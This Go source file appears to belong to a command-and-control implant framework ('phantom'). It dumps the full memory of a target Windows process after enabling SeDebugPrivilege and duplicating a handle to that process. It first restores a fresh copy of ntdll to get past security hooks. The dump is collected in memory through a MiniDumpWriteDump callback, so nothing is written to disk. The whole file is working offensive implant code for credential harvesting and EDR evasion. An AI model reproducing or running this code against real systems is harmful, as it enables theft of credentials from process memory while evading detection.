package procdump


import (
	"fmt"
	"sort"
	"sync"

	"log"

	"github.com/cryptdefender3232/phantom/implant/phantom/evasion"

	"bytes"
	"encoding/binary"
	"unsafe"

	"github.com/cryptdefender3232/phantom/implant/phantom/priv"
	"github.com/cryptdefender3232/phantom/implant/phantom/syscalls"
	"golang.org/x/sys/windows"
)

const (
	ModuleCallback = iota
	ThreadCallback
	ThreadExCallback
	IncludeThreadCallback
	IncludeModuleCallback
	MemoryCallback
	CancelCallback
	WriteKernelMinidumpCallback
	KernelMinidumpStatusCallback
	RemoveMemoryCallback
	IncludeVmRegionCallback
	IoStartCallback
	IoWriteAllCallback
	IoFinishCallback
	ReadMemoryFailureCallback
	SecondaryFlagsCallback
	IsProcessSnapshotCallback
	VmStartCallback
	VmQueryCallback
	VmPreReadCallback
	VmPostReadCallback

	S_FALSE                = 1
	S_OK                   = 0
	TRUE                   = 1
	FALSE                  = 0
	MiniDumpWithFullMemory = 0x00000002
)

type WindowsDump struct {
	data []byte
}

type outDump struct {
	chunks sync.Map
}

func (o *outDump) reassemble() []byte {
	keys := make([]uint64, 0)
	o.chunks.Range(func(k, v interface{}) bool {
		keys = append(keys, k.(uint64))
		return true
	})
	sort.Slice(keys, func(i, j int) bool { return keys[i] < keys[j] })
	lastChunckOffset := keys[len(keys)-1]
	lastChunk, ok := o.chunks.Load(lastChunckOffset)
	if !ok {
		log.Println("lastChunk not found")
		return nil
	}
	output := make([]byte, lastChunckOffset+uint64(len(lastChunk.([]byte))))
	for _, k := range keys {
		chunk, ok := o.chunks.Load(k)
		if !ok {
			log.Printf("chunk %d not found\n", k)
			return nil
		}
		copy(output[k:], chunk.([]byte))
	}
	return output
}

func (d *WindowsDump) Data() []byte {
	return d.data
}

func dumpProcess(pid int32) (ProcessDump, error) {
	var lpTargetHandle windows.Handle
	res := &WindowsDump{}
	if err := priv.SePrivEnable("SeDebugPrivilege"); err != nil {
		return res, err
	}

	hProc, err := windows.OpenProcess(syscalls.PROCESS_DUP_HANDLE, false, uint32(pid))
	currentProcHandle := windows.CurrentProcess()
	err = windows.DuplicateHandle(hProc, currentProcHandle, currentProcHandle, &lpTargetHandle, 0, false, syscalls.DUPLICATE_SAME_ACCESS)
	if err != nil {
		log.Println("DuplicateHandle failed")
		return res, err
	}

	if hProc != 0 {
		return minidump(uint32(pid), lpTargetHandle)
	}
	return res, fmt.Errorf("{{if .Config.Debug}}Could not dump process memory{{end}}")
}

func minidump(pid uint32, proc windows.Handle) (ProcessDump, error) {
	var err error
	dump := &WindowsDump{}
	err = evasion.RefreshPE(`c:\windows\system32\ntdll.dll`)
	if err != nil {
		log.Println("RefreshPE failed:", err)
		return dump, err
	}

	outData := outDump{
		chunks: sync.Map{},
	}

	callbackInfo := MiniDumpCallbackInformation{
		CallbackRoutine: windows.NewCallback(minidumpCallback),
		CallbackParam:   uintptr(unsafe.Pointer(&outData)),
	}

	err = syscalls.MiniDumpWriteDump(
		proc,
		pid,
		0,
		MiniDumpWithFullMemory,
		0,
		0,
		uintptr(unsafe.Pointer(&callbackInfo)),
	)

	if err != nil {
		return dump, err
	}
	log.Println("Dump completed, reassembling...")
	dump.data = outData.reassemble()
	log.Println("Reassembly done!")
	return dump, nil
}

type MiniDumpIOCallback struct {
	Handle      uintptr
	Offset      uint64
	Buffer      uintptr
	BufferBytes uint32
}

type MiniDumpCallbackInput struct {
	ProcessId     uint32
	ProcessHandle uintptr
	CallbackType  uint32
	Io            MiniDumpIOCallback
}

type MiniDumpCallbackOutput struct {
	Status int32
}

type MiniDumpCallbackInformation struct {
	CallbackRoutine uintptr
	CallbackParam   uintptr
}

func getCallbackInput(callbackInputPtr uintptr) (*MiniDumpCallbackInput, error) {
	callbackInput := MiniDumpCallbackInput{}
	ioCallback := MiniDumpIOCallback{}
	bufferSize := unsafe.Sizeof(callbackInput)
	data := unsafe.Slice((*byte)(unsafe.Pointer(callbackInputPtr)), int(bufferSize))
	buffReader := bytes.NewReader(data)
	err := binary.Read(buffReader, binary.LittleEndian, &callbackInput.ProcessId)
	if err != nil {
		return nil, err
	}
	var procHandle uint64
	err = binary.Read(buffReader, binary.LittleEndian, &procHandle)
	if err != nil {
		return nil, err
	}
	callbackInput.ProcessHandle = uintptr(procHandle)
	err = binary.Read(buffReader, binary.LittleEndian, &callbackInput.CallbackType)
	if err != nil {
		return nil, err
	}
	var ioHandle uint64
	err = binary.Read(buffReader, binary.LittleEndian, &ioHandle)
	if err != nil {
		return nil, err
	}
	ioCallback.Handle = uintptr(ioHandle)
	err = binary.Read(buffReader, binary.LittleEndian, &ioCallback.Offset)
	if err != nil {
		return nil, err
	}
	var ioBuffer uint64
	err = binary.Read(buffReader, binary.LittleEndian, &ioBuffer)
	if err != nil {
		return nil, err
	}
	ioCallback.Buffer = uintptr(ioBuffer)
	err = binary.Read(buffReader, binary.LittleEndian, &ioCallback.BufferBytes)
	if err != nil {
		return nil, err
	}
	callbackInput.Io = ioCallback
	return &callbackInput, nil
}

func minidumpCallback(callbackParam uintptr, callbackInputPtr uintptr, callbackOutput *MiniDumpCallbackOutput) uintptr {
	callbackInput, err := getCallbackInput(callbackInputPtr)
	if err != nil {
		log.Printf("getCallbackInput failed: %s\n", err.Error())
		return FALSE
	}
	log.Printf("minidumpCallback called: %v\n", callbackInput.CallbackType)
	switch callbackInput.CallbackType {
	case IoStartCallback:
		callbackOutput.Status = S_FALSE
	case IoWriteAllCallback:
		callbackOutput.Status = S_OK
		outData := (*outDump)(unsafe.Pointer(callbackParam))
		liveSliceSize := int(callbackInput.Io.BufferBytes)
		liveSlice := unsafe.Slice((*byte)(unsafe.Pointer(callbackInput.Io.Buffer)), liveSliceSize)
		newChunk := make([]byte, liveSliceSize)
		copy(newChunk, liveSlice)
		outData.chunks.Store(callbackInput.Io.Offset, newChunk)
	case IoFinishCallback:
		callbackOutput.Status = S_OK
	default:
		return TRUE
	}
	return TRUE
}
